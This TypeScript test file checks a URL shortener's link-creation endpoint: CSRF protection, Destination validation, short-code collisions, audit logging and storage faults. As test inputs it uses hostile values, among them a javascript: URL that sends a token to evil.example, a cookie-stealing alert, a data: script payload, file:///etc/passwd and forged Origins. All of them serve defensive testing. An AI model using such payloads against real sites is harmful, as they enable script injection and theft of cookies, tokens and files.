import { afterEach, describe, expect, it } from "vitest";
import { generateShortCode } from "../src/shortCode.ts";
import {
  auditEvents,
  insertAnswersLost,
  insertsBroken,
  openOwnerPage,
  ORIGIN,
  OWNER,
  postOwnerForm,
  PUBLIC_HOST,
  readsBroken,
  seedDeletedShortLink,
  seedShortLink,
  signedInAs,
  signedInAsOwner,
  startHarness,
  type Harness,
} from "./harness.ts";

let harness: Harness | undefined;
afterEach(async () => {
  await harness?.close();
  harness = undefined;
});

interface CreateOptions {
  origin?: string | null;
  cookie?: string | null;
  token?: string | null;
}

/** Posts the create form the way the Owner's browser would, with parts left out or changed on request. */
async function create(h: Harness, destination: string, options: CreateOptions = {}) {
  const session = await openOwnerPage(h);
  const { origin, cookie = session.cookie, token = session.token } = options;
  const fields = { destination, ...(token !== null ? { csrf: token } : {}) };
  return postOwnerForm(h, "/owner/links", { fields, cookie, ...(origin !== undefined ? { origin } : {}) });
}

const ownerPage = async (h: Harness, path = "/owner") => (await h.request(path, { headers: signedInAsOwner() })).text();

describe("the Owner creates a Short link", () => {
  it("is sent back to the Owner page, which shows the new Short link with a copy button and lists it", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    const response = await create(harness, "https://example.org/a/long/path?q=1");

    expect(response.status).toBe(303);
    expect(response.headers.get("location")).toBe("/owner?created=New00001");
    const page = await ownerPage(harness, "/owner?created=New00001");
    expect(page).toContain('<output id="created">');
    expect(page).toContain('<button type="button" data-copy="https://s.example.test/New00001">Copy</button>');
    expect(page).toContain('<script src="/owner/copy.js"></script>');
    expect(page).toContain('<tr data-short-code="New00001">');
  });

  it("makes a Short link that sends a Visitor to the Destination", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    await create(harness, "https://example.org/a/long/path?q=1");
    const followed = await harness.request("/New00001");

    expect(followed.status).toBe(302);
    expect(followed.headers.get("location")).toBe("https://example.org/a/long/path?q=1");
  });
});

describe("a create that didn't come from the Owner page", () => {
  const nothingCreated = async (h: Harness) => {
    expect(await h.linkStore.get("New00001")).toBeUndefined();
    expect(await ownerPage(h)).toContain("No Short links yet.");
  };

  it.each([
    ["an Origin from another site", { origin: "https://evil.example" }],
    ["an Origin on the same host over http", { origin: `http://${PUBLIC_HOST}` }],
    ["an Origin on the same host and another port", { origin: `${ORIGIN}:8443` }],
    ["an opaque Origin", { origin: "null" }],
    ["no Origin", { origin: null }],
    ["no anti-CSRF token", { token: null }],
    ["a wrong anti-CSRF token", { token: "A".repeat(43) }],
    ["no anti-CSRF cookie", { cookie: null }],
    ["a malformed anti-CSRF token", { token: "not a token" }],
  ])("gets 403 and creates nothing, with %s", async (_, options: CreateOptions) => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    const response = await create(harness, "https://example.org/", options);

    expect(response.status).toBe(403);
    await nothingCreated(harness);
  });

  it("gets 403 when the anti-CSRF cookie is sent twice", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });
    const { cookie } = await openOwnerPage(harness);

    const response = await create(harness, "https://example.org/", { cookie: `${cookie}; __Host-csrf=${"B".repeat(43)}` });

    expect(response.status).toBe(403);
    await nothingCreated(harness);
  });
});

describe("the anti-CSRF cookie", () => {
  it("is host-only, Secure, HttpOnly and SameSite=Strict, lasts no longer than a sign-in session (8 hours), and is kept while the Owner's browser holds it", async () => {
    harness = await startHarness();

    const first = await harness.request("/owner", { headers: signedInAsOwner() });
    const [setCookie] = first.headers.getSetCookie();
    const again = await harness.request("/owner", {
      headers: { ...signedInAsOwner(), Cookie: setCookie!.split(";", 1)[0]! },
    });

    expect(setCookie).toMatch(/^__Host-csrf=[A-Za-z0-9_-]{43}; Path=\/; Max-Age=28800; Secure; HttpOnly; SameSite=Strict$/);
    expect(again.headers.getSetCookie()).toEqual([]);
  });
});

const longDestination = (length: number) => {
  const start = "https://example.org/";
  return start + "a".repeat(length - start.length);
};

describe("a Destination that can't be shortened", () => {
  it.each([
    ["a javascript: URL", "javascript:alert(document.cookie)", "Only http and https Destinations can be shortened."],
    ["a data: URL", "data:text/html,<script>alert(1)</script>", "Only http and https Destinations can be shortened."],
    ["a file: URL", "file:///etc/passwd", "Only http and https Destinations can be shortened."],
    ["an ftp: URL", "ftp://example.org/file", "Only http and https Destinations can be shortened."],
    ["a malformed URL", "https://exa mple.org/", "That is not a complete web address."],
    ["a URL with no host", "https://", "That is not a complete web address."],
    ["a relative URL", "/just/a/path", "That is not a complete web address."],
    ["a scheme with no slashes", "http:example.org", "That is not a complete web address."],
    ["text that isn't a URL", "example dot org", "That is not a complete web address."],
    ["a URL with a line break inside", "https://example.org/a\nb", "That is not a complete web address."],
    ["nothing", "", "Paste a Destination to shorten."],
    ["a Destination over 2,048 characters", longDestination(2_049), "That Destination is over 2,048 characters."],
    ["a Destination on this service", `https://${PUBLIC_HOST}/aB3x9Kq2`, "That Destination is a Short link on this service."],
    ["a Destination on this service in capitals", `HTTPS://${PUBLIC_HOST.toUpperCase()}/aB3x9Kq2`, "That Destination is a Short link on this service."],
    ["a Destination on this service with a trailing dot", `https://${PUBLIC_HOST}./aB3x9Kq2`, "That Destination is a Short link on this service."],
    ["a Destination on this service over http and another port", `http://${PUBLIC_HOST}:8080/aB3x9Kq2`, "That Destination is a Short link on this service."],
  ])("is refused with a reason on the Owner page: %s", async (_, destination, reason) => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    const response = await create(harness, destination);

    expect(response.status).toBe(422);
    expect(response.headers.get("content-type")).toBe("text/html; charset=utf-8");
    const page = await response.text();
    expect(page).toContain(`<p role="alert">${reason}`);
    expect(page).toContain('<form method="post" action="/owner/links">');
    expect(await harness.linkStore.get("New00001")).toBeUndefined();
  });

  it("AC20: never appears in any log line", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });
    const secret = "javascript:fetch('https://evil.example/?token=Secret-Token-123')";

    await create(harness, secret);
    await create(harness, `https://${PUBLIC_HOST}/?token=Secret-Token-123`);
    await create(harness, `https://example.org/?token=Secret-Token-123${"a".repeat(2_048)}`);

    const logs = harness.logs.join("\n");
    expect(logs).not.toContain("Secret-Token-123");
    expect(logs).not.toContain("evil.example");
  });

  it("is shown back in the form, encoded, so the Owner can fix it", async () => {
    harness = await startHarness();

    const page = await (await create(harness, 'https://exa mple.org/"><b>x</b>')).text();

    expect(page).toContain('value="https://exa mple.org/&quot;&gt;&lt;b&gt;x&lt;/b&gt;"');
    expect(page).not.toContain("<b>x</b>");
  });
});

describe("a Destination that can be shortened", () => {
  it.each([
    ["an https URL", "https://example.org/path?q=1#part", "https://example.org/path?q=1#part"],
    ["an http URL", "http://example.org/", "http://example.org/"],
    ["exactly 2,048 characters", longDestination(2_048), longDestination(2_048)],
    ["a URL with spaces around it", "  https://example.org/  ", "https://example.org/"],
    ["a subdomain of this service's host", `https://www.${PUBLIC_HOST}/`, `https://www.${PUBLIC_HOST}/`],
  ])("is accepted: %s", async (_, destination, location) => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    expect((await create(harness, destination)).status).toBe(303);

    expect((await harness.request("/New00001")).headers.get("location")).toBe(location);
  });
});

/** A Short code generator that gives these codes in turn, then the last one forever. */
const codes = (...sequence: string[]) => {
  let next = 0;
  return () => sequence[Math.min(next++, sequence.length - 1)]!;
};

describe("Short codes", () => {
  it("are separate for the same Destination shortened twice", async () => {
    harness = await startHarness({ generateShortCode: codes("First001", "Second01") });

    await create(harness, "https://example.org/same");
    await create(harness, "https://example.org/same");

    const page = await ownerPage(harness);
    expect(page).toContain('<tr data-short-code="First001">');
    expect(page).toContain('<tr data-short-code="Second01">');
    expect((await harness.request("/First001")).headers.get("location")).toBe("https://example.org/same");
    expect((await harness.request("/Second01")).headers.get("location")).toBe("https://example.org/same");
  });

  it("are drawn again when one is already taken, by a working or a deleted Short link", async () => {
    harness = await startHarness({ generateShortCode: codes("Taken001", "Deleted1", "Fresh001") });
    await seedShortLink(harness, "Taken001", "https://example.org/taken");
    await seedDeletedShortLink(harness, "Deleted1");

    const response = await create(harness, "https://example.org/new");

    expect(response.headers.get("location")).toBe("/owner?created=Fresh001");
    expect((await harness.request("/Fresh001")).headers.get("location")).toBe("https://example.org/new");
    expect((await harness.request("/Taken001")).headers.get("location")).toBe("https://example.org/taken");
    expect((await harness.request("/Deleted1")).status).toBe(404);
  });

  it("are drawn again when one is taken by another Short link with the same Destination and creation time", async () => {
    harness = await startHarness({ generateShortCode: codes("Taken001", "Fresh001") });
    await seedShortLink(harness, "Taken001", "https://example.org/same");

    const response = await create(harness, "https://example.org/same");

    expect(response.headers.get("location")).toBe("/owner?created=Fresh001");
  });

  it("give up after a few taken ones, and the create fails with an error and creates nothing", async () => {
    harness = await startHarness({ generateShortCode: codes("Taken001") });
    await seedShortLink(harness, "Taken001", "https://example.org/taken");

    const response = await create(harness, "https://example.org/new");

    expect(response.status).toBe(503);
    expect(await response.text()).toContain('<p role="alert">No free Short code was found. Try again.');
    const page = await ownerPage(harness);
    expect(page.match(/<tr data-short-code=/g)).toHaveLength(1);
    expect(page).not.toContain("https://example.org/new");
  });

  it("from the real generator are 8 letters and digits", async () => {
    harness = await startHarness({ generateShortCode });

    const locations = [
      (await create(harness, "https://example.org/one")).headers.get("location"),
      (await create(harness, "https://example.org/two")).headers.get("location"),
    ];

    for (const location of locations) expect(location).toMatch(/^\/owner\?created=[A-Za-z0-9]{8}$/);
    expect(locations[0]).not.toBe(locations[1]);
  });
});

describe("audit events for creating", () => {
  it("record a Short link created with its Short code, time and outcome, and no Destination", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001", clock: () => new Date("2026-05-01T08:30:00Z") });

    await create(harness, "https://example.org/private?token=Secret-Token-123");

    expect(auditEvents(harness)).toEqual([
      {
        event: "audit",
        action: "short_link_created",
        actor: "Owner",
        outcome: "succeeded",
        shortCode: "New00001",
        time: "2026-05-01T08:30:00.000Z",
      },
    ]);
    expect(harness.logs.join("\n")).not.toContain("example.org");
  });

  it("record a create that found no free Short code as failed", async () => {
    harness = await startHarness({ generateShortCode: codes("Taken001"), clock: () => new Date("2026-05-01T08:30:00Z") });
    await seedShortLink(harness, "Taken001", "https://example.org/taken");

    await create(harness, "https://example.org/new");

    expect(auditEvents(harness)).toEqual([
      { event: "audit", action: "short_link_created", actor: "Owner", outcome: "failed", time: "2026-05-01T08:30:00.000Z" },
    ]);
  });

  it("record a create refused for its Origin or anti-CSRF token", async () => {
    harness = await startHarness({ clock: () => new Date("2026-05-01T08:30:00Z") });

    await create(harness, "https://example.org/", { origin: "https://evil.example" });
    await create(harness, "https://example.org/", { token: null });

    expect(auditEvents(harness)).toEqual([
      { event: "audit", action: "owner_request_forged", actor: "Owner", outcome: "refused", time: "2026-05-01T08:30:00.000Z" },
      { event: "audit", action: "owner_request_forged", actor: "Owner", outcome: "refused", time: "2026-05-01T08:30:00.000Z" },
    ]);
  });
});

describe("a create body that isn't the form", () => {
  const post = async (h: Harness, contentType: string, body: string) => {
    const { cookie } = await openOwnerPage(h);
    return h.request("/owner/links", {
      method: "POST",
      headers: { ...signedInAsOwner(), Origin: ORIGIN, Cookie: cookie, "Content-Type": contentType },
      body,
    });
  };

  it("gets 413 when it is over the size limit, and creates nothing", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    const response = await post(harness, "application/x-www-form-urlencoded", `destination=${"a".repeat(9_000)}`);

    expect(response.status).toBe(413);
    expect(await harness.linkStore.get("New00001")).toBeUndefined();
  });

  it("gets 415 when it isn't form-encoded, and creates nothing", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });

    const response = await post(harness, "application/json", JSON.stringify({ destination: "https://example.org/" }));

    expect(response.status).toBe(415);
    expect(await harness.linkStore.get("New00001")).toBeUndefined();
  });
});

describe("other methods on the create path", () => {
  it("answer the Owner with 405 and Allow: POST", async () => {
    harness = await startHarness();

    const response = await harness.request("/owner/links", { headers: signedInAsOwner() });

    expect(response.status).toBe(405);
    expect(response.headers.get("allow")).toBe("POST");
  });
});

describe("audit events for a refused Destination", () => {
  it("record the create as rejected, with no Short code and no Destination", async () => {
    harness = await startHarness({ clock: () => new Date("2026-05-01T08:30:00Z") });

    await create(harness, "javascript:alert('Secret-Token-123')");

    expect(auditEvents(harness)).toEqual([
      { event: "audit", action: "short_link_created", actor: "Owner", outcome: "rejected", time: "2026-05-01T08:30:00.000Z" },
    ]);
  });
});

describe("a create from a signed-in principal who isn't the Owner", () => {
  it("AC2: gets 403, creates nothing, and records refused", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });
    const { cookie, token } = await openOwnerPage(harness);
    const stranger = signedInAs({ objectId: "44444444-4444-4444-8444-444444444444", tenantId: OWNER.tenantId });

    const response = await harness.request("/owner/links", {
      method: "POST",
      headers: { ...stranger, Origin: ORIGIN, Cookie: cookie, "Content-Type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ destination: "https://example.org/", csrf: token }).toString(),
    });

    expect(response.status).toBe(403);
    expect(await harness.linkStore.get("New00001")).toBeUndefined();
    expect(auditEvents(harness)).toMatchObject([{ action: "owner_page_refused", actor: "refused", outcome: "refused" }]);
  });
});

describe("a Destination on another host this service answers on", () => {
  it.each(["shortlink.niceriver-1234.southafricanorth.azurecontainerapps.io", "SHORTLINK.NICERIVER-1234.SOUTHAFRICANORTH.AZURECONTAINERAPPS.IO."])(
    "is refused as a Short link on this service: %s",
    async (host) => {
      harness = await startHarness({
        generateShortCode: () => "New00001",
        ownHostAliases: ["shortlink.niceriver-1234.southafricanorth.azurecontainerapps.io"],
      });

      const response = await create(harness, `https://${host}/aB3x9Kq2`);

      expect(response.status).toBe(422);
      expect(await response.text()).toContain('<p role="alert">That Destination is a Short link on this service.');
      expect(await harness.linkStore.get("New00001")).toBeUndefined();
    },
  );
});

describe("the Origin a browser sends from the Owner page", () => {
  // A browser sends `Origin: null` on a form POST from a page whose referrer policy is
  // no-referrer (Fetch: serialize a request origin), so the Owner page must not use it.
  it("is its own, because the page's referrer policy keeps the origin on same-origin requests", async () => {
    harness = await startHarness();

    const response = await harness.request("/owner", { headers: signedInAsOwner() });

    expect(response.headers.get("referrer-policy")).toBe("same-origin");
  });
});

describe("a create when storage fails", () => {
  it("shows the Owner page with an error and the Destination kept, and records the create as failed", async () => {
    harness = await startHarness({ storageFaults: insertsBroken(), clock: () => new Date("2026-05-01T08:30:00Z") });

    const response = await create(harness, "https://example.org/keep-me");

    expect(response.status).toBe(503);
    const page = await response.text();
    expect(page).toContain('<p role="alert">The Short link could not be saved. Try again.');
    expect(page).toContain('value="https://example.org/keep-me"');
    expect(auditEvents(harness)).toEqual([
      { event: "audit", action: "short_link_created", actor: "Owner", outcome: "failed", time: "2026-05-01T08:30:00.000Z" },
    ]);
    expect(harness.logs.join("\n")).not.toContain("keep-me");
  });
});

describe("a create whose answer from storage is lost", () => {
  const SECRET = "https://example.org/private?token=Secret-Token-123";
  const listed = async (h: Harness) => [...(await ownerPage(h)).matchAll(/<tr data-short-code="([^"]*)">/g)].map((row) => row[1]);

  it("shows the Owner the new Short link, and is recorded as succeeded, when storage kept it", async () => {
    harness = await startHarness({ storageFaults: insertAnswersLost(), generateShortCode: codes("New00001", "Second01") });

    const response = await create(harness, SECRET);

    expect(response.status).toBe(303);
    expect(response.headers.get("location")).toBe("/owner?created=New00001");
    expect((await harness.request("/New00001")).headers.get("location")).toBe(SECRET);
    expect(await listed(harness)).toEqual(["New00001"]);
    expect(auditEvents(harness)).toMatchObject([{ action: "short_link_created", outcome: "succeeded", shortCode: "New00001" }]);
    expect(harness.logs.join("\n")).not.toContain("Secret-Token-123");
  });

  it("makes no second Short link when the storage client's own retry finds the Short code already kept", async () => {
    const answers: number[] = [];
    harness = await startHarness({
      storageFaults: insertAnswersLost({ times: 1, answers }),
      storageRetries: true,
      generateShortCode: codes("New00001", "Second01"),
    });

    const response = await create(harness, SECRET);

    // Kept, then refused as taken: the storage client really did send the same insert twice.
    expect(answers.map((status) => (status < 300 ? "kept" : status))).toEqual(["kept", 409]);
    expect(response.headers.get("location")).toBe("/owner?created=New00001");
    expect(await listed(harness)).toEqual(["New00001"]);
    expect(auditEvents(harness)).toMatchObject([{ action: "short_link_created", outcome: "succeeded", shortCode: "New00001" }]);
  });

  it("is never mistaken for another Short link that has its Short code, even with the same Destination and creation time", async () => {
    harness = await startHarness({ storageFaults: insertAnswersLost(), generateShortCode: codes("Taken001") });
    await seedShortLink(harness, "Taken001", SECRET);

    const response = await create(harness, SECRET);

    expect(response.status).toBe(503);
    expect(auditEvents(harness)).toMatchObject([{ action: "short_link_created", outcome: "failed" }]);
    expect(harness.logs.join("\n")).not.toContain("Secret-Token-123");
  });

  it.each([
    ["the insert's answer is lost", { times: Infinity }, false],
    ["the storage client's retry finds the Short code taken", { times: 1 }, true],
  ])("is recorded as failed, and draws no second Short code, when %s and the Short link can't be read again", async (_, lost, storageRetries) => {
    const drawn: string[] = [];
    const next = codes("New00001", "Second01");
    harness = await startHarness({
      storageFaults: [...insertAnswersLost(lost), ...readsBroken()],
      storageRetries,
      generateShortCode: () => {
        drawn.push(next());
        return drawn.at(-1)!;
      },
    });

    const response = await create(harness, SECRET);

    expect(response.status).toBe(503);
    expect(drawn).toEqual(["New00001"]);
    expect(auditEvents(harness)).toMatchObject([{ action: "short_link_created", outcome: "failed" }]);
    expect(harness.logs.join("\n")).not.toContain("Secret-Token-123");
  });
});

describe("a chunked create body over the size limit", () => {
  it("gets 413, not a dropped connection", async () => {
    harness = await startHarness({ generateShortCode: () => "New00001" });
    const { cookie } = await openOwnerPage(harness);
    const body = new ReadableStream<Uint8Array>({
      start(controller) {
        for (let i = 0; i < 1_000; i++) controller.enqueue(new TextEncoder().encode(i === 0 ? "destination=" : "a".repeat(1_024)));
        controller.close();
      },
    });

    const response = await harness.request("/owner/links", {
      method: "POST",
      headers: { ...signedInAsOwner(), Origin: ORIGIN, Cookie: cookie, "Content-Type": "application/x-www-form-urlencoded" },
      body,
      duplex: "half",
    } as RequestInit);

    expect(response.status).toBe(413);
    expect(await harness.linkStore.get("New00001")).toBeUndefined();
  });
});
